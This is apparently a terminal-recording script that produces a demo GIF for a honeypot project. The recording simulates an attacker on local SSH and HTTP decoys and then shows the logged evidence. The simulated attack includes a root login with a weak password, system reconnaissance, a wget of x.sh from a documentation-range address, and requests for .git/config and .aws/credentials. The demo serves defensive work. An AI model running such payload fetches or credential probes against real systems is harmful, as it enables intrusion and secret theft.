# Records the README demo. The Demo workflow (.github/workflows/demo.yml) runs
# it. To run it yourself, see docs/demo/README.md.
#
# It needs no language model, key or account: an offline stub gives the replies
# of the SSH decoy. Never add a key to this file.

Output docs/public/readme/demo.gif

Require docker
Require make
Require ssh
Require curl
Require jq

Set Shell "bash"
Set Theme "Catppuccin Mocha"
Set Width 1200
Set Height 760
Set FontSize 16
Set Padding 20
Set Framerate 20
Set TypingSpeed 35ms
Set WaitTimeout 180s

# The demo decoys on loopback instead of the full bundle on all interfaces.
Env COMPOSE_FILE "docker-compose.yml:docs/demo/quickstart/compose.yml"

# Setup, not recorded: a neutral prompt, an ssh that ignores the personal
# configuration and known hosts, and a curl that ends its output with a newline.
Hide
Type `PS1='\[\e[32m\]demo@gideon\[\e[0m\]:~$ '`
Enter
Type `ssh() { command ssh -F /dev/null -o UserKnownHostsFile=/dev/null -o GlobalKnownHostsFile=/dev/null "$@"; }`
Enter
Type `curl() { command curl -w '\n' "$@"; }`
Enter
Sleep 500ms
Type "clear"
Enter
Wait+Line /demo@gideon:~\$\s*$/
Show
Sleep 500ms

# Scene 1: build and start.
Type "make gideon.start"
Sleep 300ms
Enter
Wait+Screen /Container gideon\s+Started/
Wait+Line /demo@gideon:~\$\s*$/
Sleep 2s

# Scene 2: startup banner and logs.
Type "clear"
Enter
Sleep 300ms
Type "docker logs gideon"
Sleep 300ms
Enter
Wait+Screen /Deception, powered by AI/
Wait+Screen /Started 6 of 6 service/
Wait+Line /demo@gideon:~\$\s*$/
Sleep 4s

# Scene 3: an attacker logs in to the SSH decoy.
Type "clear"
Enter
Sleep 300ms
Type "ssh root@localhost -p 2222"
Sleep 300ms
Enter
Wait+Line /\(yes\/no.*\)\?\s*$/
Sleep 1s
Type "yes"
Enter
Wait+Line /password:\s*$/
Sleep 400ms
Type "123456"
Enter
Wait+Line /root@ubuntu:~\$\s*$/
Sleep 600ms

# Look around.
Type "whoami"
Enter
Wait+Line /root@ubuntu:~\$\s*$/
Sleep 700ms

Type "uname -a"
Enter
Wait+Screen /GNU\/Linux/
Wait+Line /root@ubuntu:~\$\s*$/
Sleep 1s

Type "ls -la"
Enter
Wait+Screen /deploy\.sh/
Wait+Line /root@ubuntu:~\$\s*$/
Sleep 1500ms

Type "cat /etc/passwd | head -5"
Enter
Wait+Screen /nologin/
Wait+Line /root@ubuntu:~\$\s*$/
Sleep 1500ms

# Files seem to persist within the session.
Type 'echo "print(6 * 7)" > run.py'
Enter
Wait+Line /root@ubuntu:~\$\s*$/
Sleep 400ms

Type "cat run.py"
Enter
Wait+Line /root@ubuntu:~\$\s*$/
Sleep 600ms

Type "python3 run.py"
Enter
Wait+Screen /42/
Wait+Line /root@ubuntu:~\$\s*$/
Sleep 1s

# A container inside the decoy.
Type "echo 'FROM alpine' > Dockerfile"
Enter
Wait+Line /root@ubuntu:~\$\s*$/
Sleep 400ms

Type "docker build -t demo ."
Enter
Wait+Screen /FINISHED/
Wait+Line /root@ubuntu:~\$\s*$/
Sleep 1500ms

Type "docker run demo echo hello from docker"
Enter
Wait+Line /root@ubuntu:~\$\s*$/
Sleep 1s

# 203.0.113.0/24 is reserved for documentation (RFC 5737). The decoy only
# answers with text: nothing is downloaded.
Type "wget http://203.0.113.10/x.sh"
Enter
Wait+Screen /saved \[1843/
Wait+Line /root@ubuntu:~\$\s*$/
Sleep 1800ms

Type "history"
Enter
Wait+Screen /\d+\s+history/
Wait+Line /root@ubuntu:~\$\s*$/
Sleep 2s

Type "exit"
Enter
Wait+Line /demo@gideon:~\$\s*$/
Sleep 1s

# Scene 4: a scanner probes the HTTP decoys.
Type "clear"
Enter
Sleep 300ms
Type "curl -i localhost:8080"
Enter
Wait+Screen /401 Unauthorized/
Wait+Line /demo@gideon:~\$\s*$/
Sleep 1500ms

Type "curl localhost:8090/.git/config"
Enter
Wait+Screen /repositoryformatversion/
Wait+Line /demo@gideon:~\$\s*$/
Sleep 2s

Type "clear"
Enter
Sleep 300ms
Type "curl localhost:8090/.aws/credentials"
Enter
Wait+Screen /aws_access_key_id/
Wait+Line /demo@gideon:~\$\s*$/
Sleep 2s

# Scene 5: everything above is evidence. The filter leaves out the addresses.
Type "clear"
Enter
Sleep 300ms
Type `docker logs gideon 2>&1 | grep Event | jq -c '.event | [.Msg, .Password+.Command+.RequestURI]'`
Sleep 300ms
Enter
Wait+Screen /Login Attempt","123456"\]/
Wait+Screen /aws\/credentials"\]/
Wait+Line /demo@gideon:~\$\s*$/
Sleep 4s

Type `docker logs gideon 2>&1 | grep '"Command":"wget' | jq '.event | {Msg, Command, ArtifactURLs}'`
Sleep 300ms
Enter
Wait+Screen /"ArtifactURLs": \[/
Wait+Line /demo@gideon:~\$\s*$/
Sleep 5s
